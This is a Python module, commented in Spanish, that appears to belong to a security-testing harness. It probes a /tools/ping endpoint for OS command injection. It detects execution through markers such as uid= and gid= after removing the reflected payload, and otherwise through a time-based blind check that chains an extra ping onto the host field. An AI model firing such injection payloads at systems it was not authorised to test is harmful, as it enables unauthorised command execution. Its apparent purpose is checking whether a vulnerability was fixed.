"""Command injection: ataca /tools/ping con metacharacteres.

Deteccion robusta sin falsos positivos:
  - STRONG: tokens que NUNCA aparecen en HTML/CSS normal
    (CMDINJECTED_TOKEN, uid=, gid=). Si estan tras quitar el eco del
    payload -> ejecucion confirmada.
  - WEAK: 'root', 'www-data', etc. solo si ademas hay salida real de
    ping (descarta el ':root {' del CSS y ejemplos hardcoded).
  - BLIND time-based: si nada de lo anterior dispara, inyecta un ping
    largo y mide latencia. Si tarda >> baseline -> inyeccion ciega
    confirmada. Tras parchear (regex IP + sin shell) no ejecuta -> sin
    delay -> no dispara.
"""
import html
import time
from urllib.parse import unquote

KEY = "cmd"
SHARED_SESSION = False

STRONG = ["CMDINJECTED_TOKEN", "uid=", "gid="]
WEAK = ["root", "www-data", "Administrator", "Administrador", "NT AUTHORITY"]
_PING_SIGNS = ("bytes from", "PING", "TTL=", "ttl=", "Reply from",
               "Respuesta desde", "Estadisticas de ping",
               "paquetes: enviados")


def _median(xs):
    s = sorted(xs)
    n = len(s)
    if n == 0:
        return 0.0
    mid = n // 2
    return s[mid] if n % 2 else (s[mid - 1] + s[mid]) / 2.0


def _echo_variants(payload: str) -> list:
    """Formas en que el payload puede volver reflejado en la pagina.

    El formulario re-pinta el valor enviado, y lo hace ESCAPADO: un
    payload con `&` reaparece como `&amp;`. Borrar solo la forma cruda
    dejaba el token del propio payload en el texto y lo contabamos como
    ejecucion del servidor — un falso positivo que marcaba como
    vulnerable a un objetivo correctamente parcheado.
    """
    raw = str(payload)
    variants = {
        raw,
        raw.replace("%0a", "\n"),
        html.escape(raw),                 # & -> &amp;   " -> &quot;
        html.escape(raw, quote=False),
        html.escape(raw).replace("&#x27;", "'"),
        unquote(raw),
        html.escape(unquote(raw)),
    }
    # Las mas largas primero: borrar la forma completa antes que sus partes.
    return sorted((v for v in variants if v), key=len, reverse=True)


def _confirmed(text: str, payload: str) -> list:
    # Quitar el eco del payload en TODAS sus formas antes de buscar
    # indicadores, para no auto-confirmar con el propio payload.
    cleaned = text or ""
    for variant in _echo_variants(payload):
        cleaned = cleaned.replace(variant, "")
    hits = [s for s in STRONG if s in cleaned]
    if hits:
        return hits
    if any(sig in cleaned for sig in _PING_SIGNS):
        return [w for w in WEAK if w in cleaned]
    return []


def run(attacker):
    attacker._start_clock()
    url = f"{attacker.base_url}/tools/ping"
    payloads = attacker.payloads(KEY)
    for payload in payloads:
        r = attacker._post(url, data={"host": payload}, timeout=10)
        if r is None:
            continue
        hit = _confirmed(r.text, str(payload))
        if hit:
            return attacker._ok(
                KEY, url, payload=payload, snippet=r.text[:200],
                description="Ejecucion arbitraria de comandos del sistema "
                            "(separador shell sin sanitizar).",
                evidence={"indicators": hit, "http_status": r.status_code},
            )

    # ---- Refuerzo: BLIND time-based (omitido en modo fast/e2e) ----
    # Varias muestras + mediana para descartar picos de red. Confirmamos
    # solo si el MEJOR caso inyectado (min) sigue muy por encima del
    # baseline mediano: un parche (regex IP, sin shell) no introduce delay.
    if not getattr(attacker, "fast", False):
        try:
            base_host = "127.0.0.1"
            base_samples = []
            for _ in range(3):
                t0 = time.time()
                attacker._post(url, data={"host": base_host}, timeout=15)
                base_samples.append(time.time() - t0)
            t_base = _median(base_samples)
            # inyectar un ping de ~6s extra (SO-agnostico: -n / -c)
            delay_payload = (base_host
                             + " & ping -n 6 127.0.0.1 "
                             + "|| ping -c 6 127.0.0.1")
            inj_samples = []
            for _ in range(2):
                t0 = time.time()
                attacker._post(url, data={"host": delay_payload},
                               timeout=20)
                inj_samples.append(time.time() - t0)
            t_inj = min(inj_samples)
            if t_inj - t_base > 3.0 and t_inj > t_base * 1.8:
                return attacker._ok(
                    KEY, url, payload=delay_payload,
                    snippet=(f"baseline~{t_base:.2f}s "
                             f"inyeccion(min)~{t_inj:.2f}s"),
                    description="Blind Command Injection confirmada por "
                                "latencia (ping encadenado).",
                    evidence={"baseline_s": round(t_base, 3),
                              "injected_s": round(t_inj, 3),
                              "samples": {"base": [round(x, 3) for x in
                                                   base_samples],
                                          "inj": [round(x, 3) for x in
                                                  inj_samples]},
                              "technique": "time-based blind"},
                    confidence="medium",
                )
        except Exception:
            pass

    return attacker._fail(KEY, url, payload=payloads[0])
